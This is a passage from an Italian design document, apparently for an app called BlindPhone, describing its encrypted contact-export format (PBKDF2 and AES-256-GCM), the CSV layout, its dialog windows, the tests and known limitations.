| **D7** | (a) Il file cifrato è la scelta proposta |
| **D8** | (c) Generata di partenza: 16 caratteri in quattro gruppi, minuscole e cifre senza 0, 1, o, i, l (circa 79 bit), con la possibilità di scriverne una di almeno 12 caratteri |
| **D9** | (a) Avviso, solo per il CSV in chiaro: il file cifrato in una cartella di rete resta illeggibile |

### 11.2 Il formato cifrato

Estensione `.bprubrica`. Il contenuto è il CSV del §3, lo stesso che si esporta in chiaro.

| Parte | Contenuto |
|---|---|
| Firma | Una riga ASCII leggibile con il Blocco note: «BlindPhone: rubrica cifrata. Si apre importandola in BlindPhone, con la password.» |
| Intestazione | Versione del formato (1), funzione di derivazione (1 = PBKDF2-HMAC-SHA256), iterazioni (600.000), sale di 16 byte, nonce di 12 byte, lunghezza dell'etichetta (16), tipo del contenuto (1 = CSV di BlindPhone) |
| Contenuto | Il CSV cifrato con AES-256-GCM |
| Etichetta | I 16 byte di autenticazione |

- **L'intestazione è autenticata** come dato associato: chi abbassa le iterazioni scritte nel file ottiene un file che non si apre, nemmeno con la password giusta.
- **Il file si controlla prima di chiedere la password**: se non è una rubrica cifrata, se viene da una versione più recente o se è incompleto lo si dice subito. Le iterazioni fuori dall'intervallo fra 100.000 e 10 milioni si rifiutano, per non bloccare la postazione su un file costruito apposta.
- **Password sbagliata e file alterato non si distinguono**, ed è una proprietà della cifratura autenticata: la voce dice entrambe le possibilità.
- **La password si normalizza** in forma composta prima della derivazione: la stessa «à» scritta in due modi apre lo stesso file. Una password che ha la forma di una generata si accetta anche senza trattini e con le maiuscole; le password scelte si rispettano lettera per lettera.
- **Il CSV in chiaro non tocca il disco**: si compone e si cifra in memoria, e all'importazione si decifra in memoria e si legge da lì (`CsvContactSource.FromContent`). I vettori di byte in chiaro si azzerano dopo l'uso; le voci lette restano stringhe, che non si possono azzerare.
- **La versione 2 porta anche l'elenco dei colleghi**, e si scrive solo quando l'elenco c'è: versione del formato 2, tipo del contenuto 2 = sequenza di parti, ognuna con un byte di tipo, quattro di lunghezza e il valore. La parte 1 è il CSV di sempre, la 2 l'elenco dei colleghi in UTF-8, una riga per collega. Una parte di tipo sconosciuto si salta. Senza elenco il file resta di versione 1, byte per byte come prima. Le ragioni sono nel §13 di [ANALISI-ELENCO-COLLEGHI-CLOUD.md](ANALISI-ELENCO-COLLEGHI-CLOUD.md).

### 11.3 Il CSV

Come al §3: punto e virgola, UTF-8 con BOM, righe CRLF, voci in ordine alfabetico. I titoli sono quelli che il riconoscimento abbina da solo al primo passo, verificato da una prova: «Ente» e non «Organizzazione», nessuna colonna «Tipo» o «Categoria». Il file si scrive in un temporaneo nella stessa cartella e poi si rinomina, così un'esportazione interrotta non lascia un file a metà con il nome giusto.

### 11.4 Le finestre

- `ExportContactsWindow`: la forma con due pulsanti di opzione, la password generata in una casella di testo (non delle password: va letta e annotata), «Genera un'altra password» e «Copia la password». La copia chiede a Windows di non tenere la password nella cronologia degli appunti né di mandarla agli altri dispositivi, con i formati `CanIncludeInClipboardHistory` e `CanUploadToCloudClipboard`.
- `ContactsPasswordWindow`: la password per aprire il file cifrato, con la casella «Mostra la password mentre la scrivi» per chi la riceve dettata.
- Nella procedura di importazione la rubrica cifrata è una provenienza in più, riconosciuta dalla firma prima dei backup e indipendentemente dall'estensione. Il passo dell'abbinamento non compare.

### 11.5 Un difetto trovato dalle prove

Sostituire un file tenuto aperto da Excel fa rispondere a Windows «accesso negato», e l'esportazione avrebbe detto «Windows non concede di scrivere in questa cartella»: la causa sbagliata, il difetto che `ContactFileErrors` esiste per evitare. Ora l'esportazione controlla se il file è aperto e lo dice.

### 11.6 Prove

`EsportazioneRubricaTests`, 49 prove: abbinamento automatico dei titoli, forma del file, regola delle formule nei due sensi, ritorno dal disco e dal file cifrato con tutti i campi che si reimportano, password sbagliata, byte alterato, iterazioni abbassate o fuori misura, file troncato, versione più recente, firma riconosciuta dal contenuto, forme della password, scrittura sostitutiva con il file aperto, avviso per le cartelle di rete.

### 11.7 Limiti noti

- Una voce che ha solo numeri di casa, fax o «altro» non torna reimportando: l'importazione dei CSV legge interno, telefono e cellulare. Quei numeri restano leggibili nella colonna «Altri numeri».
- Note e provenienza si esportano ma non si reimportano: le voci reimportate prendono come provenienza il file da cui arrivano.
- V3, V5 e V6 restano da fare con l'ente.
